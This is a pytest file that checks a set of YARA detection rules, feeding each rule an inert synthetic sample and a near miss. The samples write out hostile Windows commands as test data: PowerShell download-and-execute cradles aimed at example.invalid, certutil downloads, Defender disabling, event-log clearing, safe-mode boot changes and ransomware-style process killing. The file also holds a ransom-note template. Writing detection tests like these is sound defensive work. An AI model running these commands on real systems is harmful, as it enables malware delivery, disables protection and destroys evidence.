"""33.4: a test for each public YARA rule that no test named. For each rule,
an inert synthetic input that has every part of its condition matches, and a
near miss without one part does not. These pin the current thresholds
(benign-corpus questions are owner items M29, M32, S-Y1-4).
Domains are reserved (.invalid); nothing here runs."""

from pathlib import Path

import pytest

from detectors.yara_engine import YARA_AVAILABLE, YaraEngine

pytestmark = pytest.mark.skipif(not YARA_AVAILABLE, reason="yara-python not installed")
RULES = Path(__file__).resolve().parent.parent / "rules"

ONION = "a" * 56 + ".onion"
LNK_HEADER = b"\x4c\x00\x00\x00\x01\x14\x02\x00" + b"\x00" * 68
ONE_HEADER = bytes.fromhex("e4525c7b8cd8a74d") + b"\x00" * 24
FDSO = bytes.fromhex("e716e3bd65261145a4c48d4d0b7a9eac")
EXTENSIONS = b" ".join(e.encode() for e in (
    ".docx", ".xlsx", ".pptx", ".pdf", ".jpg", ".sql", ".mdb", ".pst", ".vmdk", ".vhdx",
    ".bak", ".accdb"))
ENCRYPTOR = EXTENSIONS + b" CryptEncrypt CryptGenRandom FindFirstFileW FindNextFileW decrypt readme"

CASES = {
    "PDF_AutoLaunch_Action": (
        b"%PDF-1.4\n1 0 obj << /OpenAction << /S /JavaScript /JS (app.alert(1)) >> >>",
        b"%PDF-1.4\n1 0 obj << /Names << /JavaScript 2 0 R >> >>"),         # no /OpenAction, /AA
    "Ransomware_Stops_Services_And_Processes": (
        b"net stop sqlwriter & taskkill /f /im sqlservr.exe /im mysqld.exe /im winword.exe "
        b"/im excel.exe /im outlook.exe",
        b"taskkill /f /im sqlservr.exe /im mysqld.exe /im winword.exe /im excel.exe"),  # 4 targets
    "Ransomware_Safe_Mode_Boot": (
        b"bcdedit /set {default} safeboot minimal",
        b"bcdedit /set {default} bootmenupolicy legacy"),
    "Event_Log_Clearing": (
        b"wevtutil cl security",
        b"wevtutil qe security /c:5 /f:text"),                             # a query
    "Ransomware_Encryptor_Target_Extensions": (
        b"MZ" + b"\x00" * 62 + ENCRYPTOR,
        b"ZM" + b"\x00" * 62 + ENCRYPTOR),                                # not an executable
    "Ransom_Note_Tor_Negotiation": (
        f"Files encrypted. Install Tor Browser, open {ONION}, quote your ID to decrypt.".encode(),
        f"Files encrypted. Open {ONION}, quote your ID to decrypt.".encode()),  # no Tor mention
    "LNK_Shortcut_Runs_Script_Host": (
        LNK_HEADER + "powershell -w hidden iex $a".encode("utf-16le"),
        LNK_HEADER + "powershell -w hidden -File a.ps1".encode("utf-16le")),   # CR-54: an administrator's
    "HTA_Application_With_Script_Execution": (
        b'<hta:application id="a"/><script>new ActiveXObject("WScript.Shell").Run("x")</script>',
        b'<html><script>new ActiveXObject("WScript.Shell").Run("x")</script></html>'),
    "Script_Encoder_Encoded_Block": (
        b"<script>#@~^AQAAAA==W@#@&AAAAAA==^#~@</script>",
        b"<script>#@~^AQA==</script>"),                                    # too short
    "OneNote_Embedded_Script_Or_Program": (
        ONE_HEADER + FDSO + b"\x00" * 16 + b"invoice.hta",
        b"\x00" * 32 + FDSO + b"\x00" * 16 + b"invoice.hta"),             # not a .one section
    "LOLBin_Download_Command": (
        b"certutil -urlcache -split -f http://example.invalid/a.bin a.bin",
        b"certutil -hashfile a.bin SHA256"),
    "PowerShell_Defender_Tampering": (
        b"Set-MpPreference -DisableRealtimeMonitoring $true",
        b"Get-MpPreference | Select-Object DisableRealtimeMonitoring"),
    "Crypto_Ransom_Extortion_Combo": (
        b"Your files are encrypted. Send the payment in bitcoin within 48 hours or the key is "
        b"lost forever.",
        b"Files are encrypted. Send the payment in bitcoin within 48 hours or the key is "
        b"lost forever."),                                                 # not addressed to "your"
    "PowerShell_Download_Cradle": (
        b"powershell -nop -w hidden -c \"IEX (New-Object Net.WebClient).DownloadString("
        b"'http://example.invalid/a')\"",
        b"powershell (New-Object Net.WebClient).DownloadFile('http://example.invalid/a.jpg', 'a.jpg')"),
}


@pytest.fixture(scope="module")
def engine():
    return YaraEngine(rules_dir=str(RULES))


def _rules(engine, tmp_path, data):
    p = tmp_path / "sample.bin"
    p.write_bytes(data)
    return {m.rule for m in engine.scan_file(str(p)).matches}


@pytest.mark.parametrize("rule", sorted(CASES))
def test_the_rule_fires_on_every_part_of_its_condition(engine, tmp_path, rule):
    assert rule in _rules(engine, tmp_path, CASES[rule][0])


@pytest.mark.parametrize("rule", sorted(CASES))
def test_a_near_miss_does_not_fire(engine, tmp_path, rule):
    assert rule not in _rules(engine, tmp_path, CASES[rule][1])


URL = "'http://example.invalid/a'"


@pytest.mark.parametrize("text", [
    f"powershell IEX (New-Object Net.WebClient).DownloadString({URL})",
    f"powershell -c \"(New-Object Net.WebClient).DownloadString({URL}) | iex\"",
    f"powershell iex(Invoke-WebRequest {URL}).Content",
    f"#powershell\r\n$c = (New-Object Net.WebClient).DownloadString({URL})\r\niex $c",
    "powershell iex([Text.Encoding]::UTF8.GetString([Convert]::FromBase64String('eA==')))",
    f"powershell -WindowStyle Hidden -c Invoke-WebRequest {URL} -OutFile a.jpg",
    f"powershell -nop -w hidden -c (New-Object Net.WebClient).DownloadFile({URL}, 'a.jpg')",
    f"powershell -c \"(New-Object Net.WebClient).DownloadFile({URL},'%TEMP%\\a.exe');Start-Process '%TEMP%\\a.exe'\"",
    f"powershell (New-Object Net.WebClient).DownloadFile({URL},'a.exe');start a.exe",
    f"powershell (New-Object Net.WebClient).DownloadFile({URL},$p); & $p",
    f"cmd /c powershell \"(New-Object Net.WebClient).DownloadFile({URL}, '%TEMP%\\a.exe')\" & %TEMP%\\a.exe",
    f"s = \"powershell (New-Object Net.WebClient).DownloadFile({URL},'a.exe')\" & _\r\n  \";Invoke-Item a.exe\"",
])
@pytest.mark.parametrize("encoding", ["ascii", "utf-16-le"])
def test_a_cradle_runs_what_it_downloads(engine, tmp_path, text, encoding):
    assert "PowerShell_Download_Cradle" in _rules(engine, tmp_path, text.encode(encoding))


@pytest.mark.parametrize("text", [
    # CR-52: "powershell" and a download somewhere in a file run nothing
    f"# PowerShell: a QR code as a picture\n$w = New-Object Net.WebClient\n$w.DownloadFile({URL}, 'a.jpg')\n'done'",
    f"powershell $list = [xml](New-Object Net.WebClient).DownloadString({URL}); $list.root.Call",
    "PowerShell module\nMock Invoke-WebRequest { }\n$bytes = [Convert]::FromBase64String($hash)",
    "powershell " + "Get-Item iex " + "x " * 300 + f"DownloadString({URL})",        # too far away
    f"powershell Invoke-WebRequest {URL} -OutFile a.jpg; pixiexplorer; Restart-Process",
    # how ordinary software says it is installed; the script and web layers look at it
    f"To install it: powershell -c \"irm {URL} | iex\"",
])
def test_a_download_alone_is_no_cradle(engine, tmp_path, text):
    assert "PowerShell_Download_Cradle" not in _rules(engine, tmp_path, text.encode())


@pytest.mark.parametrize("text", [
    b"/OpenAction << /S /JavaScript >>", b"/AA << /O 5 0 R >> /JS (x)", b"/AA<</O 5 0 R>>/JS(x)",
    b"/AA 5 0 R /JS 7 0 R", b"/AA\r\n<< /O 5 0 R >> /JS <FEFF>", b"/AA%x\n<< >> /JS%x\n(y)",
    b"/OpenAction 5 0 R /Launch"], ids=range(7))
def test_what_a_pdf_does_by_itself_is_seen_however_it_is_written(engine, tmp_path, text):
    assert "PDF_AutoLaunch_Action" in _rules(engine, tmp_path, b"%PDF-1.7\n1 0 obj << " + text)


@pytest.mark.parametrize("text", [
    b"Idv/wA0Yq7/AAL5I/6l7TP+kO3/AOaMVd/gXy R+R/JSsGXy/poY",        # Apple's cursor.pdf
    b"P/G//AAXjlM8fUNsZ973B&#xA;S+UPLa6a7/JS8JQBTP8t", b"x/AA/9aX/JS/8t=", b"x/AA\n8aXz/JS\n9t+8 "],
    ids=range(4))
def test_letters_of_a_picture_are_no_action_of_a_pdf(engine, tmp_path, text):
    assert "PDF_AutoLaunch_Action" not in _rules(engine, tmp_path, b"%PDF-1.6\n" + text)


def test_every_public_rule_has_a_test():
    names = {line.split()[1] for p in RULES.glob("*.yar")
             for line in p.read_text(encoding="utf-8").splitlines() if line.startswith("rule ")}
    tests = Path(__file__).parent
    named = {n for n in names
             if any(n in t.read_text(encoding="utf-8") for t in tests.glob("test_*.py"))}
    assert names - named == set()
